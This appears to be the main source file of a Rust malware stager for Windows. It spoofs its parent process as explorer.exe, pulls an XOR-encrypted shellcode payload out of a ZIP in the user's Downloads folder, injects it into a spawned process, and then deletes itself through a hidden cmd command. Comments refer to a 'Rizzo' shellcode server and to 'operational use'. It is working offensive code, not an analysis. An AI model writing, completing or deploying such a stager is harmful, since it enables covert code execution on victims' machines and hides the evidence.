mod config;
mod injection;
mod ppid_spoof;
mod utils;

use std::os::windows::process::CommandExt;
const CREATE_NO_WINDOW: u32 = 0x0800_0000;

fn self_delete() {
    if let Ok(path) = std::env::current_exe() {
        let cmd = format!("ping -n 3 127.0.0.1 >nul && del /f /q \"{}\"", path.display());
        let _ = std::process::Command::new("cmd")
            .args(["/c", &cmd])
            .creation_flags(CREATE_NO_WINDOW)
            .spawn();
    }
}

fn main() {
    // Stage 1: Find a benign parent process to spoof (explorer.exe)
    let parent_pid = match ppid_spoof::find_pid("explorer.exe") {
        Some(pid) => pid,
        None => return,
    };

    // Stage 2: Fetch shellcode from Rizzo at runtime.
    // Format: https://<rizzo-host>:1337/api/shellcode/<id>
    // Find the ZIP in %USERPROFILE%\Downloads
    let downloads = match std::env::var("USERPROFILE") {
        Ok(p) => std::path::PathBuf::from(p).join("Downloads"),
        Err(_) => return,
    };

    let zip_path = match std::fs::read_dir(&downloads).ok().and_then(|entries| {
        entries
            .filter_map(|e| e.ok())
            .map(|e| e.path())
            .find(|p| p.extension().and_then(|x| x.to_str()) == Some("zip"))
    }) {
        Some(p) => p,
        None => return,
    };

    let zip_bytes = match std::fs::read(&zip_path) {
        Ok(b) => b,
        Err(_) => return,
    };

    const MAGIC: &[u8] = b"RIZZOPLD";
    let pos = match zip_bytes.windows(8).position(|w| w == MAGIC) {
        Some(p) => p,
        None => return,
    };

    let len = u32::from_le_bytes(zip_bytes[pos+8..pos+12].try_into().unwrap_or([0;4])) as usize;
    let encrypted = &zip_bytes[pos+12..pos+12+len];
    let key = unsafe { config::STAGER_CONFIG.key() };
    let shellcode: Vec<u8> = encrypted.iter().enumerate().map(|(i, b)| b ^ key[i % key.len()]).collect();

    // Stage 3: Spawn sacrificial process with spoofed parent, inject shellcode
    if let Err(e) = injection::inject(parent_pid, &shellcode) {
        // Silently swallow errors in production.
        // Logging only during dev — remove before operational use.
        let _ = e;
    }

    self_delete();
}
